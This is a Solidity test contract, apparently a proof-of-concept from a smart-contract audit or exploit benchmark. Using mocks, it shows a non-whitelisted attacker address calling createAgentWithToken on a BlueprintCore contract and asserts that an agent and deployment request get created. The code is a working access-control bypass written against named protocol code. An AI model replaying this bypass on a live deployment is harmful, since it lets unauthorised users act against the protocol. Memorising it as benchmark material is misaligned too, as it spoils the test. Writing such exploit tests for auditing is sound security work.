// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_201_L11_r1 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        address attacker = makeAddr("attacker");
        // attacker is NOT whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        // fund attacker and approve the protocol to charge the create-agent fee
        mockToken.mint(attacker, 1000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("attacker-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithToken,
            (pid, "cHJvcG9zYWw=", address(0), "app.crestal.network", address(mockToken))
        );

        // forbidden action: non-whitelisted user creates an agent
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: createAgentWithToken reverted for non-whitelisted user");

        // assert the forbidden effect: an agent/deployment was actually created for the attacker
        assertTrue(
            blueprint.getLatestUserProjectID(attacker) == pid, "no project created for non-whitelisted attacker"
        );
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(attacker);
        assertTrue(reqId != 0, "no deployment request created for non-whitelisted attacker");
        (,, uint256 status,,) = _status(reqId);
        assertTrue(status != 0, "deployment request not registered");
    }

    function _status(bytes32 reqId) private view returns (Status, address, uint256, uint256, uint256) {
        // wrapper to avoid stack-too-deep; only status matters
        BlueprintCore.DeploymentStatus memory ds = blueprint.requestDeploymentStatus(reqId);
        return (ds.status, ds.deployWorkerAddr, uint256(ds.status), 0, 0);
    }
}
